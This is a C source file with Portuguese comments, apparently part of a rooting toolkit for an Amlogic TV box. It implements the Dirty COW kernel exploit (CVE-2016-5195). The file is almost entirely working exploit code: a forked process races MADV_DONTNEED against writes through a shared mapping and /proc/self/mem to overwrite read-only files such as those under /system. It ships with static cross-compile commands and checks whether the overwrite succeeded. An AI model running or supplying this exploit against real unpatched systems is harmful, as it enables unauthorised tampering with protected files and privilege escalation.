/* dirtyc0w.c — CVE-2016-5195 (Dirty COW), C puro, sem pthreads.
 *
 *   dirtyc0w <arquivo> [valor]
 *
 * Tenta escrever `valor` (default "PWNED") no começo de <arquivo> raceando
 * get_user_pages (COW) contra MADV_DONTNEED: um filho derruba a página do
 * mapeamento compartilhado em loop enquanto o pai escreve pelo mapeamento e
 * por /proc/self/mem. Funciona com /system montado read-only nos kernels
 * <= 4.8; o fix do CVE chegou no 4.9, então em kernels novos a escrita não
 * sobrevive à corrida e o programa sai 1 (o arquivo não muda).
 *
 * Saída: 0 = escreveu (verificado relendo o arquivo); 1 = não escreveu;
 * 2 = erro de uso. Toda linha começa com "dirtyc0w:".
 *
 * Compilar (estático, para a caixa Amlogic p212):
 *   zig cc -target aarch64-linux-musl  -O2 -static -o dirtyc0w-aarch64     root/dirtyc0w.c
 *   zig cc -target arm-linux-musleabihf -O2 -static -o dirtyc0w-armeabi-v7a root/dirtyc0w.c
 */
#include <errno.h>
#include <fcntl.h>
#include <signal.h>
#include <stdio.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <sys/wait.h>
#include <unistd.h>

#define RACE_MS 8000   /* teto da corrida, em ms */
#define TICK_US 20000  /* espera entre tentativas, em us */

static size_t minsize(size_t a, size_t b) { return a < b ? a : b; }

int main(int argc, char **argv)
{
    if (argc < 2) {
        fprintf(stderr, "dirtyc0w: uso: %s <arquivo> [valor]\n", argv[0]);
        return 2;
    }
    const char *value = argc > 2 ? argv[2] : "PWNED";
    size_t vlen = strlen(value);

    int fd = open(argv[1], O_RDWR | O_CLOEXEC);
    if (fd < 0)
        fd = open(argv[1], O_RDONLY | O_CLOEXEC); /* /system ro: abre só leitura */
    int ro = (fcntl(fd, F_GETFL) & O_ACCMODE) == O_RDONLY;
    if (fd < 0) {
        fprintf(stderr, "dirtyc0w: open %s: %s\n", argv[1], strerror(errno));
        return 1;
    }

    struct stat st;
    if (fstat(fd, &st) != 0) {
        fprintf(stderr, "dirtyc0w: fstat %s: %s\n", argv[1], strerror(errno));
        return 1;
    }
    size_t maplen = (size_t)st.st_size;
    if (maplen == 0)
        maplen = 4096; /* arquivo vazio: mapeia a página mesmo assim */

    char *map = mmap(NULL, maplen, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
    int wr = 1;
    if (map == MAP_FAILED && errno == EACCES) {
        /* fd só-leitura (mount ro): PROT_WRITE em MAP_SHARED exige fd
         * gravável. Mapeia só leitura — a escrita do CVE sai por
         * /proc/self/mem (get_user_pages) de qualquer jeito. */
        map = mmap(NULL, maplen, PROT_READ, MAP_SHARED, fd, 0);
        wr = 0;
    }
    if (map == MAP_FAILED) {
        int e = errno;
        /* mmap MAP_SHARED de arquivo de 0 bytes falha (ENXIO): grava 1 byte
         * e mapeia de novo (só funciona se o arquivo for gravável). */
        if (e == ENXIO && st.st_size == 0 && write(fd, "\0", 1) >= 0) {
            map = mmap(NULL, maplen, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
            wr = 1;
        }
        if (map == MAP_FAILED) {
            fprintf(stderr, "dirtyc0w: mmap %s (%zu bytes, fd %s): %s\n",
                    argv[1], maplen, ro ? "ro" : "rw", strerror(e));
            return 1;
        }
    }

    int memfd = open("/proc/self/mem", O_RDWR | O_CLOEXEC);

    pid_t racer = fork();
    if (racer == 0) {
        /* filho: derruba a página sem parar (é a janela da corrida) */
        for (;;)
            madvise(map, maplen, MADV_DONTNEED);
    }
    if (racer < 0)
        fprintf(stderr, "dirtyc0w: aviso: fork falhou (%s); sigo sem o filho MADV_DONTNEED\n",
                strerror(errno));

    size_t check = minsize(vlen, maplen);
    char buf[128];
    int wrote = 0;
    for (int elapsed = 0; elapsed < RACE_MS && !wrote; elapsed += TICK_US / 1000) {
        /* corrida 1: escrita direta no mapeamento compartilhado (se gravável) */
        if (wr)
            memcpy(map, value, check);
        /* corrida 2: escrita por /proc/self/mem (get_user_pages) */
        if (memfd >= 0) {
            ssize_t w = pwrite(memfd, value, check, (off_t)(intptr_t)map);
            if (w < 0) {
                /* segue: a corrida 1 basta */
            }
        }
        usleep(TICK_US);
        /* verifica: relê o arquivo do zero (page cache / disco) */
        int vfd = open(argv[1], O_RDONLY | O_CLOEXEC);
        if (vfd >= 0) {
            ssize_t n = read(vfd, buf, sizeof buf);
            close(vfd);
            if (n >= (ssize_t)check && memcmp(buf, value, check) == 0)
                wrote = 1;
        }
    }

    if (racer > 0) {
        kill(racer, SIGKILL);
        waitpid(racer, NULL, 0);
    }
    if (memfd >= 0)
        close(memfd);
    munmap(map, maplen);
    close(fd);

    if (wrote) {
        printf("dirtyc0w: ESCREVEU %s = \"%s\" (kernel vulnerável ao CVE-2016-5195)\n",
               argv[1], value);
        return 0;
    }
    printf("dirtyc0w: NAO ESCREVEU %s (kernel >= 4.9 tem o fix; use su/unshare/magisk)\n",
           argv[1]);
    return 1;
}
